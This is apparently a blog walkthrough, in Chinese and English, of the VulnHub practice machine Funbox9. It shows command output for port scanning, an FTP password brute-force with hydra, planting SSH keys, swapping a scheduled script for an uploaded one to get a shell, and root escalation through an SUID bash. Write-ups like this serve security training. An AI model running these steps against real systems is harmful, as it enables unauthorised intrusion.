---
date: 2025-05-27T21:14:14+08:00
title : 'VulnHub-Funbox9'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sVC -O 192.168.31.195 -p 21,22,80,3306 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-27 09:24 EDT
Nmap scan report for funbox9 (192.168.31.195)
Host is up (0.00062s latency).

PORT     STATE SERVICE VERSION
21/tcp   open  ftp     ProFTPD 1.3.5e
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--   1 ftp      ftp           169 Jun  5  2021 welcome.msg
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 48:39:31:22:fb:c2:03:44:a7:4e:c0:fa:b8:ad:2f:96 (RSA)
|   256 70:a7:74:5e:a3:79:60:28:1a:45:4c:ab:5c:e7:87:ad (ECDSA)
|_  256 9c:35:ce:f6:59:66:7f:ae:c4:d1:21:16:d5:aa:56:71 (ED25519)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Wellcome to Funbox: Gaokao !
3306/tcp open  mysql   MySQL 5.7.34-0ubuntu0.18.04.1
| ssl-cert: Subject: commonName=MySQL_Server_5.7.34_Auto_Generated_Server_Certificate
| Not valid before: 2021-06-05T15:15:30
|_Not valid after:  2031-06-03T15:15:30
|_ssl-date: TLS randomness does not represent time
| mysql-info:
|   Protocol: 10
|   Version: 5.7.34-0ubuntu0.18.04.1
|   Thread ID: 3
|   Capabilities flags: 65535
|   Some Capabilities: Support41Auth, FoundRows, Speaks41ProtocolOld, SupportsTransactions, SwitchToSSLAfterHandshake, IgnoreSigpipes, ODBCClient, DontAllowDatabaseTableColumn, Speaks41ProtocolNew, ConnectWithDatabase, SupportsLoadDataLocal, InteractiveClient, LongColumnFlag, SupportsCompression, LongPassword, IgnoreSpaceBeforeParenthesis, SupportsAuthPlugins, SupportsMultipleStatments, SupportsMultipleResults
|   Status: Autocommit
|   Salt: j{C<N8Zex\x16V%\x0C\x0B|k~3\x0EI
|_  Auth Plugin Name: mysql_native_password
MAC Address: 08:00:27:34:A8:0B (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.72 seconds

$ lftp 192.168.31.195 -u anonymous
```

密码:

```text
lftp anonymous@192.168.31.195:~> ls -la
drwxr-xr-x   2 ftp      ftp          4096 Jun  5  2021 .
drwxr-xr-x   2 ftp      ftp          4096 Jun  5  2021 ..
-rw-r--r--   1 ftp      ftp           169 Jun  5  2021 welcome.msg
lftp anonymous@192.168.31.195:/> get welcome.msg
169 bytes transferred
lftp anonymous@192.168.31.195:/> exit

$ cat welcome.msg
Welcome, archive user %U@%R !

The local time is: %T

This is an experimental FTP server.  If you have any unusual problems,
please report them via e-mail to <sky@%L>.


This is Funbox: Gaokao welcome page used to inform you about this challange. I created this vm for beginners and others. This is not a very easy box !!! You have to understand "the matrix" to get root-access. It's between CTF and a realife vm.

$ hydra -l sky -P /usr/share/wordlists/rockyou-top-1000.txt ftp://192.168.31.195 -I -e nsr
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2025-05-27 09:45:44
[DATA] max 16 tasks per 1 server, overall 16 tasks, 1003 login tries (l:1/p:1003), ~63 tries per task
[DATA] attacking ftp://192.168.31.195:21/
[STATUS] 346.00 tries/min, 346 tries in 00:01h, 657 to do in 00:02h, 16 active
[STATUS] 354.50 tries/min, 709 tries in 00:02h, 294 to do in 00:01h, 16 active
[21][ftp] host: 192.168.31.195   login: sky   password: thebest
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2025-05-27 09:48:08

$ lftp 192.168.31.195 -u sky
```

密码: thebest

```text
lftp sky@192.168.31.195:~> ls -la
drwxr-xr-x   3 sky      sky          4096 Jun  6  2021 .
drwxr-xr-x   5 root     root         4096 Jun  5  2021 ..
-rw-------   1 sky      sky            56 Jun  5  2021 .bash_history
-r--r--r--   1 sky      sky           220 Jun  5  2021 .bash_logout
-r--r--r--   1 sky      sky          3771 Jun  5  2021 .bashrc
-r--r--r--   1 sky      sky           807 Jun  5  2021 .profile
drwxr-----   2 root     root         4096 Jun  5  2021 .ssh
-rwxr-x---   1 sky      sarah          66 Jun  6  2021 user.flag
-rw-------   1 sky      sky          1489 Jun  5  2021 .viminfo
lftp sky@192.168.31.195:~> mv .ssh/ a
```

重命名成功

```text
lftp sky@192.168.31.195:~> ls -la
drwxr-xr-x   3 sky      sky          4096 May 27 13:50 .
drwxr-xr-x   5 root     root         4096 Jun  5  2021 ..
drwxr-----   2 root     root         4096 Jun  5  2021 a
-rw-------   1 sky      sky            56 Jun  5  2021 .bash_history
-r--r--r--   1 sky      sky           220 Jun  5  2021 .bash_logout
-r--r--r--   1 sky      sky          3771 Jun  5  2021 .bashrc
-r--r--r--   1 sky      sky           807 Jun  5  2021 .profile
-rwxr-x---   1 sky      sarah          66 Jun  6  2021 user.flag
-rw-------   1 sky      sky          1489 Jun  5  2021 .viminfo
lftp sky@192.168.31.195:~> mkdir .ssh
mkdir 成功，建立 `.ssh'
lftp sky@192.168.31.195:~> cd .ssh/
lftp sky@192.168.31.195:~/.ssh> put .ssh/authorized_keys
573 bytes transferred
lftp sky@192.168.31.195:~/.ssh> ls -la
drwxr-xr-x   2 sky      sky          4096 May 27 13:50 .
drwxr-xr-x   4 sky      sky          4096 May 27 13:50 ..
-rw-r--r--   1 sky      sky           573 Mar 11 13:14 authorized_keys
$ ssh sky@192.168.31.195
sky@192.168.31.195's password:
```

登录不了

```text
lftp sky@192.168.31.195:~> cat user.flag
#!/bin/sh
echo "Your flag is:88jjggzzZhjJjkOIiu76TggHjoOIZTDsDSd"
68 bytes transferred

lftp sky@192.168.31.195:/home> cat /etc/ssh/sshd_config
...
#ClientAliveInterval 0
#ClientAliveCountMax 3
#UseDNS no
#PidFile /var/run/sshd.pid
#MaxStartups 10:30:100
#PermitTunnel no
#ChrootDirectory none
#VersionAddendum none
AllowUsers lucy
# no default banner path
#Banner none

# Allow client to pass locale environment variables
AcceptEnv LANG LC_*

# override default of no subsystems
Subsystem sftp  /usr/lib/openssh/sftp-server

# Example of overriding settings on a per-user basis
#Match User anoncvs
#       X11Forwarding no
#       AllowTcpForwarding no
#       PermitTTY no
#       ForceCommand cvs server
PasswordAuthentication yes
```

做限制了

```text
$ mysql --skip-ssl -u sky -h 192.168.31.195 -p
Enter password:thebest

MySQL [skys_db]> show tables;
+-------------------+
| Tables_in_skys_db |
+-------------------+
| user              |
+-------------------+
1 row in set (0.002 sec)

MySQL [skys_db]> select * from user;
Empty set (0.003 sec)
```

我们重新看一下这个

```text
lftp sky@192.168.31.195:~> cat user.flag
#!/bin/sh
echo "Your flag is:88jjggzzZhjJjkOIiu76TggHjoOIZTDsDSd"
68 bytes transferred
```

是个脚本，我们传个脚本看看

```text
lftp sky@192.168.31.195:~> mv user.flag 1
```

重命名成功

```text
lftp sky@192.168.31.195:~> put re.sh
54 bytes transferred
lftp sky@192.168.31.195:~> mv re.sh user.flag
```

重命名成功

```text
lftp sky@192.168.31.195:~> chmod +x user.flag

(remote) sarah@funbox9:/home/sarah$ id
uid=1002(sarah) gid=1002(sarah) groups=1002(sarah)
(remote) sarah@funbox9:/home/sarah$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1113504 Jun  6  2019 /bin/bash
(remote) sarah@funbox9:/home/sarah$ /bin/bash -p
(remote) root@funbox9:/home/sarah# id
uid=1002(sarah) gid=1002(sarah) euid=0(root) egid=0(root) groups=0(root),1002(sarah)
(remote) root@funbox9:/home/sarah# cd /root/
(remote) root@funbox9:/root# ls
root.flag
(remote) root@funbox9:/root# cat root.flag


  █████▒█    ██  ███▄    █  ▄▄▄▄    ▒█████  ▒██   ██▒     ▄████  ▄▄▄       ▒█████   ██ ▄█▀▄▄▄       ▒█████
▓██   ▒ ██  ▓██▒ ██ ▀█   █ ▓█████▄ ▒██▒  ██▒▒▒ █ █ ▒░    ██▒ ▀█▒▒████▄    ▒██▒  ██▒ ██▄█▒▒████▄    ▒██▒  ██▒
▒████ ░▓██  ▒██░▓██  ▀█ ██▒▒██▒ ▄██▒██░  ██▒░░  █   ░   ▒██░▄▄▄░▒██  ▀█▄  ▒██░  ██▒▓███▄░▒██  ▀█▄  ▒██░  ██▒
░▓█▒  ░▓▓█  ░██░▓██▒  ▐▌██▒▒██░█▀  ▒██   ██░ ░ █ █ ▒    ░▓█  ██▓░██▄▄▄▄██ ▒██   ██░▓██ █▄░██▄▄▄▄██ ▒██   ██░
░▒█░   ▒▒█████▓ ▒██░   ▓██░░▓█  ▀█▓░ ████▓▒░▒██▒ ▒██▒   ░▒▓███▀▒ ▓█   ▓██▒░ ████▓▒░▒██▒ █▄▓█   ▓██▒░ ████▓▒░
 ▒ ░   ░▒▓▒ ▒ ▒ ░ ▒░   ▒ ▒ ░▒▓███▀▒░ ▒░▒░▒░ ▒▒ ░ ░▓ ░    ░▒   ▒  ▒▒   ▓▒█░░ ▒░▒░▒░ ▒ ▒▒ ▓▒▒▒   ▓▒█░░ ▒░▒░▒░
 ░     ░░▒░ ░ ░ ░ ░░   ░ ▒░▒░▒   ░   ░ ▒ ▒░ ░░   ░▒ ░     ░   ░   ▒   ▒▒ ░  ░ ▒ ▒░ ░ ░▒ ▒░ ▒   ▒▒ ░  ░ ▒ ▒░
 ░ ░    ░░░ ░ ░    ░   ░ ░  ░    ░ ░ ░ ░ ▒   ░    ░     ░ ░   ░   ░   ▒   ░ ░ ░ ▒  ░ ░░ ░  ░   ▒   ░ ░ ░ ▒
          ░              ░  ░          ░ ░   ░    ░           ░       ░  ░    ░ ░  ░  ░        ░  ░    ░ ░
                                 ░

You did it !
THX for playing Funbox: GAOKAO !

I look forward to see this screenshot on twitter: @0815R2d2
```
